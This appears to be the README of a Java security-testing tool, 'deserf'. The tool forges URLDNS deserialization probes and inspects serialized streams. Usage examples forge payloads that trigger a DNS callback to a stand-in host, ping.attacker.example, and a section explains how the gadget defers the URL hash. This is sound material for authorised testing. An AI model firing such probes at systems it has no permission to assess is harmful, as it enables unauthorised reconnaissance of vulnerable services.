# deserf

Java deserialization payload forge with URLDNS probe generation and stream verification for authorised security testing (Java).

deserf forges standard Java serialization streams for verification-oriented assessments and inspects existing streams without executing anything beyond the standard deserialization itself. Its first gadget is the classic URLDNS probe: a serialized `java.util.HashMap` holding one `java.net.URL` whose hash state is deferred so that deserialization on a target resolves the host exactly once, giving you a DNS-only callback beacon for blind detection of deserialization entry points.

## Features

- URLDNS gadget forge producing bytes that start with the Java stream magic `ac ed 00 05` (tested: `UrlDnsForgeTest.forgeProducesStreamHeaderBytes`).
- Round-trip guarantee: forged payloads deserialize to a `HashMap` containing exactly one `URL` with the requested protocol, host and path (tested: `UrlDnsForgeTest.roundTripReadsSingleUrlEntry`).
- Deterministic output: identical forge arguments produce identical bytes (tested: `UrlDnsForgeTest.forgeIsDeterministic`).
- Offline generation: forging triggers zero URL handler invocations on the generating machine (tested: `UrlDnsCallbackTest.forgeTouchesNoStreamFactoryHandler`).
- Pinned callback semantics: deserializing a forged payload invokes the URL stream handler resolve path exactly once; a control stream without the deferred hash state triggers zero (tested: `UrlDnsCallbackTest.deserializationResolvesHostExactlyOnce`, `UrlDnsCallbackTest.cachedHashShortCircuitsDeserialization`).
- `verify` walks a stream and reports the object graph: class names in first-encounter order, map and collection structure, values and hash codes (tested: `DeserfCliTest.verifyWalksCraftedNestedMapStream`, `GraphWalkerTest`).
- `verify` flags classes outside the JDK as unexpected and exits non-zero (tested: `DeserfCliTest.verifyFlagsUnexpectedClassesInText`).
- `verify --json` emits machine-readable output that decodes cleanly (tested: `DeserfCliTest.verifyJsonDecodesWithExpectedClassList`).
- `verify` installs a non-resolving URL stream handler factory, so inspecting a hostile stream cannot trigger DNS on your machine (mechanism tested: `SilentUrlHandler` semantics in `UrlDnsCallbackTest.deserializationResolvesHostExactlyOnce`).
- `magic` checks the stream header and version; a corrupted first byte exits non-zero (tested: `DeserfCliTest.magicPassesOnForgedPayload`, `DeserfCliTest.magicFailsOnCorruptedFirstByte`).
- Hex dump of payloads (tested: `HexDumpTest`, `DeserfCliTest.forgeHexPrintsHexDump`).
- Gadget registry with `list` (tested: `DeserfCliTest.listPrintsUrldns`).
- Unknown gadgets, unknown flags, unknown modes and duplicate flags are usage errors with exit code 2 (tested: `DeserfCliTest.unknownGadgetIsUsageError` and friends).

## Install

Requires JDK 21 or newer and Maven.

```bash
git clone https://github.com/fecailabs/deserf && cd deserf
mvn -B -q package
java -jar target/deserf-0.1.0.jar -h
```

The forged jar carries the `Add-Opens: java.base/java.net` manifest attribute, so `java -jar` works without extra JVM flags. If you run the classes directly from the classpath instead, launch with `--add-opens java.base/java.net=ALL-UNNAMED`; forge fails with an actionable error otherwise.

## Usage

```bash
deserf list
deserf forge --gadget urldns --url "http://ping.attacker.example/canary-9f2" -o payload.bin [--hex]
deserf verify -f payload.bin [--json]
deserf magic -f payload.bin [--json] [-q]
deserf -version
deserf -h
```

Forge a payload and inspect it:

```console
$ java -jar target/deserf-0.1.0.jar forge --gadget urldns --url "http://ping.attacker.example/canary-9f2" -o payload.bin
wrote payload.bin (282 bytes)

$ java -jar target/deserf-0.1.0.jar magic -f payload.bin
file: payload.bin
size: 282 bytes
header: ac ed 00 05
stream version: 5
result: ok

$ java -jar target/deserf-0.1.0.jar verify -f payload.bin
file: payload.bin
size: 282 bytes
header: ac ed 00 05 (ok)
classes (3):
  java.util.HashMap
  java.net.URL
  java.lang.String
unexpected: none
- java.util.HashMap (map) value="size=1" hash=250421012
  - key: java.net.URL (value) value="http://ping.attacker.example/canary-9f2" hash=-860919757
  - value: java.lang.String (value) value="deserf" hash=-1335249913
verdict: clean
```

Print a hex dump instead of writing a file:

```console
$ java -jar target/deserf-0.1.0.jar forge --gadget urldns --url "http://ping.attacker.example/canary-9f2" --hex
00000000  ac ed 00 05 73 72 00 11  6a 61 76 61 2e 75 74 69  ....sr..java.uti
00000010  6c 2e 48 61 73 68 4d 61  70 05 07 da c1 c3 16 60  l.HashMap......`
...
```

A corrupted header fails with a non-zero exit code:

```console
$ java -jar target/deserf-0.1.0.jar magic -f corrupted.bin; echo "exit=$?"
deserf: invalid stream header: 00 ed 00 05
file: corrupted.bin
size: 282 bytes
header: 00 ed 00 05
expected: ac ed 00 05
result: invalid header
exit=1
```

## Options

| Flag | Meaning |
| --- | --- |
| `--gadget NAME` | Gadget to forge; see `list` (currently `urldns`). |
| `--url URL` | Probe URL; the host is resolved by the target during deserialization. Requires `http` or `https` and a non-empty host. |
| `-o FILE` | Write payload bytes to `FILE`. |
| `--hex` | Print a hex dump of the payload to stdout. |
| `-f FILE` | Input stream to inspect (`verify`, `magic`). |
| `--json` | Emit JSON instead of text (`verify`, `magic`). |
| `-q` | Quiet: suppress status and detail lines; exit codes carry the verdict (`magic -q` prints nothing on success). |
| `-version` | Print version. |
| `-h` | Print usage. |

Exit codes: `0` ok, `1` verification or IO failure, `2` usage error.

## URLDNS semantics

The forged stream contains a `HashMap` with one `URL` and a marker value. Forge follows the known technique:

1. The URL is constructed with a silent stream handler, so generation never resolves DNS.
2. `HashMap.put` caches the URL hash; the gadget then resets the private `hashCode` field to `-1` via reflection, deferring computation.
3. `HashMap` serialization writes no key hashes, and the stream carries `hashCode = -1`.
4. On a target machine, `HashMap.readObject` recomputes `hash(key)`, `URL.hashCode()` delegates to the platform stream handler and resolves the host once: your DNS callback.

The tests pin these semantics on the current JDK with a counting factory: zero handler invocations during forge and deserialization, exactly one handler resolve during a target-style deserialization of the forged payload, and zero for the no-reset control. On modern JDKs deep reflection into `java.net` needs `--add-opens java.base/java.net=ALL-UNNAMED`; the forged jar manifest carries `Add-Opens` so `java -jar` works unattended.

## Verification-only scope

deserf is for authorised security testing and research. Only use it against systems you own or are explicitly permitted to assess.

The tool is deliberately verification-oriented: URLDNS is a safe, DNS-only probe. It executes no gadget code beyond standard Java serialization mechanics, collects no exploit primitives and ships no execution gadgets. `verify` and `magic` only parse; `verify` additionally installs a non-resolving URL handler factory so inspecting hostile streams cannot leak DNS lookups from your workstation.

## Checks

```bash
mvn -B -q package
```

Runs the full JUnit 5 suite; the build must be green before any commit.

## License

MIT, see [LICENSE](LICENSE).
